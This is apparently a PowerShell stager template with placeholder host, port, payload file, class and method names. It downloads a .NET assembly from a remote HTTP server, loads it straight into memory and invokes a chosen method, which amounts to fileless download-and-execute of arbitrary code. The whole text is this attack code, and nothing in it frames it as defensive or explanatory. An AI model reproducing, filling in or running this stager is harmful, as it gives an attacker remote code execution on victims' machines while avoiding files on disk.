$data = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/{payload_file}');
$assem = [System.Reflection.Assembly]::Load($data);
$class = $assem.GetType("{payload_class}");
$method = $class.GetMethod("{payload_method}");
$emptyargs = [string[]]@();
$arguments = [object[]]@(,$emptyargs);
$method.Invoke($null, $arguments);
